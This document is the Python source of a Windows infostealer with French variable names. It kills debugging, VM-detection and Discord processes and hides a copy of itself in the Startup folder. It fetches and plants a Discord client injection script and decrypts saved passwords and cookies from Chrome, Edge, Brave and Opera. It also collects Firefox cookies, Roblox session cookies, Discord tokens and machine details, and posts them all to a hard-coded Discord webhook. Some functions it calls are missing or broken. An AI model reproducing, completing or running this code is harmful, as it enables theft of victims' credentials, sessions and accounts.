import requests, os,ntpath,re, sqlite3,json,sys,win32crypt,psutil,shutil,ctypes
from shutil import copy2
from base64 import b64decode
from win32crypt import CryptUnprotectData
from subprocess import PIPE, Popen
from tempfile import mkdtemp, gettempdir
from Crypto.Cipher import AES

nom_utilisateur = os.getlogin()
nom_pc = os.getenv("COMPUTERNAME")

def killprocess():
  blackListedPrograms = ["httpdebuggerui", "wireshark", "fiddler", "regedit", "cmd", "taskmgr","vboxservice", "df5serv", "processhacker", "vboxtray", "vmtoolsd", "vmwaretray","ida64", "ollydbg", "pestudio", "vmwareuser", "vgauthservice", "vmacthlp","x96dbg", "vmsrvc", "x32dbg", "vmusrvc", "prl_cc", "prl_tools", "xenservice","qemu-ga", "joeboxcontrol", "ksdumperclient", "ksdumper", "joeboxserver"]
  for i in ['discord', 'discordtokenprotector', 'discordcanary', 'discorddevelopment', 'discordptb']:
    blackListedPrograms.append(i)
  for proc in psutil.process_iter():
    if any(procstr in proc.name().lower() for procstr in blackListedPrograms):
      try:
        proc.kill()
      except (psutil.NoSuchProcess, psutil.AccessDenied):
        pass
      
  
def startup():
  try:
    roaming = os.getenv("appdata")
    startup_loc = ntpath.join(roaming, 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup')
    scopy = shutil.copy2(sys.argv[0], startup_loc)
    ctypes.windll.kernel32.SetFileAttributesW(scopy, 2)
  except:pass

def injectionnn():
  global notrewebhook
  icon = "https://ae01.alicdn.com/kf/HTB1sAIaoMKTBuNkSne1q6yJoXXaS/Astro-Boy-Mascot-Costume-Fancy-Dress-Party-Costume-Adult-Size-Cartoon-Character-Cute-Mascot-Halloween-Party.jpg_640x640.jpg"
  color = "1184274"
  messagefooter = "Astro GuyEdit :smile_cat:"
  hook_reg = "api/webhooks"
  injection_url = "https://raw.githubusercontent.com/Rdimo/Discord-Injection/master/Injection-clean.js"
  webhook = notrewebhook
  appdata = os.getenv("localappdata")
  startup_loc = ntpath.join(os.getenv("appdata"), 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup')
  for _dir in os.listdir(appdata):
    if 'discord' in _dir.lower():
      discord = appdata + os.sep + _dir
      for __dir in os.listdir(ntpath.abspath(discord)):
        if re.match(r'app-(\d*\.\d*)*', __dir):
          app = ntpath.abspath(ntpath.join(discord, __dir))
          modules = ntpath.join(app, 'modules')
          if not ntpath.exists(modules):
            return
          for ___dir in os.listdir(modules):
            if re.match(r"discord_desktop_core-\d+", ___dir):
              inj_path = modules + os.sep + ___dir + f'\\discord_desktop_core\\'
              if ntpath.exists(inj_path):
                if startup_loc not in sys.argv[0]:
                    try:
                      os.makedirs(inj_path + 'initiation', exist_ok=True)
                    except PermissionError:
                      pass
                if hook_reg in webhook:
                  f = requests.get(injection_url).text.replace("%WEBHOOK%", webhook).replace("auto_buy_nitro: true", "auto_buy_nitro: false").replace("Discord Injection By github.com/Rdimo・https://github.com/Rdimo/Discord-Injection", messagefooter).replace("https://raw.githubusercontent.com/Rdimo/images/master/Discord-Injection/discord atom.png", icon).replace("8363488", color)
                else:
                  return
                try:
                  with open(inj_path + 'index.js', 'w', errors="ignore") as indexFile:
                    indexFile.write(f)
                except PermissionError:
                  pass
                os.startfile(app + sep + _dir + '.exe')

def injector():
  killprocess()
  startup()
  injectionnn()


def initialize():
  global notrewebhook
  notrewebhook = "https://canary.discord.com/api/webhooks/1077196044984664076/X9UIvKNnT_LKe3WpZD6p76HbVhDH6GfZMgj35P0EUZquSAgiWCRePLblKCMO5QTNt8q2"
  password_nav()
  try:
    injector()
  except:
    pass
  try:
    pc_info()
  except:
    pass
  try:
    password_nav()
  except:
    pass
  try:
    minecraft()
  except:
    pass
  try:
    cookie_stl()
  except:
    pass
  try:
    tken()
  except:
    pass
  try:
    os.remove(f"./cookie_{nom_utilisateur}.txt")
  except:
    pass
  try:
    os.remove(f"./pswd_{nom_utilisateur}.txt")
  except:
    pass


def pc_info():
  global notrewebhook
  p = Popen("wmic csproduct get uuid", shell=True,
                  stdin=PIPE, stdout=PIPE, stderr=PIPE)
  hwid = (p.stdout.read() + p.stderr.read()).decode().split("\n")[1]
  info = f"IP Publiiccc(acking): {requests.get('http://ipinfo.io/json').json()['ip']}\nPC name: {os.getenv('COMPUTERNAME')}\nUsername: {os.getenv('UserName')}\nHWID: {hwid}"
  embed = {
      "description": f"Information PC:```{info}```",
      "title": f":white_check_mark: - `New Client: *{nom_utilisateur}*`"
  }
  result = requests.post(notrewebhook, json={"embeds": [embed]})


def laclestpbg_chrome(path) -> str:
        if not ntpath.exists(path):
            return None
        with open(path, "r", encoding="utf-8") as f:
            c = f.read()
        local_state = json.loads(c)
        try:
            master_key = b64decode(local_state["os_crypt"]["encrypted_key"])
            nice_value = CryptUnprotectData(master_key[5:], None, None, None, 0)[1]
            return nice_value
        except KeyError:
            return None

def decrypt_val(buff, master_key) -> str:
        try:
            iv = buff[3:15]
            payload = buff[15:]
            cipher = AES.new(master_key, AES.MODE_GCM, iv)
            decrypted_pass = cipher.decrypt(payload)
            decrypted_pass = decrypted_pass[:-16].decode()
            return decrypted_pass
        except Exception as e:
            return f'Failed to decrypt "{str(buff)}" | key: "{str(master_key)}\nException: {e}"'

def cookie_stl():
  global list_cookie, robloxcookies, notrewebhook
  list_cookie = []
  robloxcookies = []
  cookie_firefox()
  grabCookies()
  list_cookie.extend(robloxcookies)
  lc = "".join(list_cookie)
  robloxcookies = "\n".join(robloxcookies)
  if len(robloxcookies) < 4:
    robloxembed = {
      "description": f"```no roblox avaible``` :(",
      "title": f":red_car:  - `roblox from *{nom_utilisateur}*`"
    }
  else:
    robloxembed = {
      "description": f"roblox:\n {robloxcookies}```",
      "title": f":red_car:  - `roblox from *{nom_utilisateur}*`"
    }
  result = requests.post(notrewebhook, json={"embeds": [robloxembed]} )
  embed = {
      "description": f"cooooki3 steeeelllzaaadd:\n {lc}```",
      "title": f":cook: - `ckie from *{nom_utilisateur}*`"
  }
  result = requests.post(notrewebhook, json={"embeds": [embed]} )
  if str(result.status_code) != "204":
    f = open(f"cookie_{nom_utilisateur}.txt", "w+")
    f.write(lc)
    f.close()
    nembed = {
      "description": f"cooooki3 steeeelllzaaadd:\n (file with)```",
      "title": f":cook: - `ckie from *{nom_utilisateur}*`"
    }
    files = {
      'file': (f'./cookie_{nom_utilisateur}.txt', open(f'./cookie_{nom_utilisateur}.txt', 'rb')),
    }
    r = requests.post(notrewebhook, json={"embeds": [nembed]}, files=files)
  else:
    pass


def password_nav():
  global list_pass, notrewebhook
  list_pass = []
  pswd_chrome()
  pswd_other()
  lp = "\n".join(list_pass)
  embed = {
      "description": f"pswwrd steeeelllzaaadd:\n{lp}```",
      "title": f":flushed: - `psxd of *{nom_utilisateur}*`"
  }
  result = requests.post(notrewebhook, json={"embeds": [embed]})
  if str(result.status_code) != "204":
    f = open(f"pswd_{nom_utilisateur}.txt", "w+")
    f.write(lp)
    f.close()
    nembed = {
      "description": f"pwdddddd steeeelllzaaadd:\n (file with)```",
      "title": f":flushed: - `pwd from *{nom_utilisateur}*`"
    }
    files = {
      'file': (f'./pswd_{nom_utilisateur}.txt', open(f'./pwd_{nom_utilisateur}.txt', 'rb')),
    }
    r = requests.post(notrewebhook, json={"embeds": [nembed]}, files=files)

def pswd_other():
  global list_pass
  local = os.getenv('LOCALAPPDATA')
  roaming = os.getenv('APPDATA')
  browser_loc = {
      "Brave": f"{local}\\BraveSoftware\\Brave-Browser",
      "Edge": f"{local}\\Microsoft\\Edge",
      "Opera": f"{roaming}\\Opera Software\\Opera Stable",
      "OperaGX": f"{roaming}\\Opera Software\\Opera GX Stable",
  }
  for name, path in browser_loc.items():
        decrypt_files(path, name)
        

def pswd_chrome():
  global list_pass
  try:
    list_pass.append("**    - CHROME:**```")
    appdata = os.getenv("localappdata")
    chrome = ntpath.join(appdata, 'Google', 'Chrome', 'User Data')
    chrome_regex = re.compile(r'^(profile\s\d*)|(default)|(guest profile)$', re.IGNORECASE | re.MULTILINE)
    chrome_key = laclestpbg_chrome(ntpath.join(chrome, "Local State"))
    for prof in os.listdir(chrome):
      if re.match(chrome_regex, prof):
          login_db = ntpath.join(chrome, prof, 'Login Data')
          conn = sqlite3.connect(login_db)
          cursor = conn.cursor()
          cursor.execute("SELECT action_url, username_value, password_value FROM logins")
          for r in cursor.fetchall():
              url = r[0]
              username = r[1]
              encrypted_password = r[2]
              decrypted_password = decrypt_val(encrypted_password, chrome_key)
              if url != "":
                  list_pass.append(f"Domain: {url}\nUser: {username}\nPass: {decrypted_password}\n\n==========================")
          cursor.close()
          conn.close()
  except Exception as e:
    pass

def cookie_firefox():
  global list_cookie
  if sys.platform == "win32" or sys.platform == "cygwin":
      path = os.path.join(os.path.expanduser("~"), "AppData\\Roaming\\Mozilla\\Firefox\\Profiles")
  elif sys.platform == "darwin":
      path = os.path.join(os.path.expanduser("~"), "Library/Application Support/Firefox/Profiles")
  else:
      path = os.path.join(os.path.expanduser("~"), ".mozilla/firefox")
  subfolders = os.listdir(path)
  for subfolder in subfolders:
      cookies_file = os.path.join(os.path.join(path, subfolder), "cookies.sqlite")
      if os.path.isfile(cookies_file):
          break
  conn = sqlite3.connect(cookies_file)
  c = conn.cursor()
  c.execute("SELECT * FROM moz_cookies")
  for result in c.fetchall():
      host = result[4]
      user = result[2]
      if host != "":
        list_cookie.append(f"HOST KEY: {host} | NAME: {user} | VALUE: {result[3]}\n")
  conn.close()

def grabCookies():
        global robloxcookies, list_cookie
        appdata = os.getenv('LOCALAPPDATA')
        chrome_user_data = ntpath.join(appdata, 'Google', 'Chrome', 'User Data')
        chrome_reg = re.compile(r'(^profile\s\d*)|default|(guest profile$)', re.IGNORECASE | re.MULTILINE)
        chrome_key = laclestpbg_chrome(ntpath.join(chrome_user_data, "Local State"))
        dire = mkdtemp(), gettempdir()
        for prof in os.listdir(chrome_user_data):
            if re.match(chrome_reg, prof):
                login_db = ntpath.join(chrome_user_data, prof, 'Network', 'cookies')
                conn = sqlite3.connect(login_db)
                cursor = conn.cursor()
                cursor.execute("SELECT host_key, name, encrypted_value from cookies")
                for r in cursor.fetchall():
                    host = r[0]
                    user = r[1]
                    decrypted_cookie = decrypt_val(r[2], chrome_key)
                    if host != "":
                        list_cookie.append(f"HOST KEY: {host} | NAME: {user} | VALUE: {decrypted_cookie}\n")
                    if '_|WARNING:-DO-NOT-SHARE-THIS.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items.|_' in decrypted_cookie:
                        robloxcookies.append(decrypted_cookie)
                cursor.close()
                conn.close()

def tken():
    list_tken = []
    local = os.getenv('LOCALAPPDATA')
    roaming = os.getenv('APPDATA')
    paths = {
        'Discord': roaming + '\\Discord',
        'Discord Canary': roaming + '\\discordcanary',
        'Discord PTB': roaming + '\\discordptb',
        'Google Chrome': local + '\\Google\\Chrome\\User Data\\Default',
        'Opera': roaming + '\\Opera Software\\Opera Stable',
        'Brave': local + '\\BraveSoftware\\Brave-Browser\\User Data\\Default',
        'Yandex': local + '\\Yandex\\YandexBrowser\\User Data\\Default'
    }
    message = ""
    for platform, path in paths.items():
          if not os.path.exists(path):
            continue
          tokens = find_tokens(path)
          if len(tokens) > 0:
            for token in tokens:
                message = message + f"{platform}: ```{token}```\n" 
          else:
            message = message + f'No tkens found on {platform}.\n' 
    embed = {
          "description": message,
          "title": f":coin:` - tkn of  *{nom_utilisateur}*`",
    }
    result = requests.post(notrewebhook, json={"embeds": [embed]})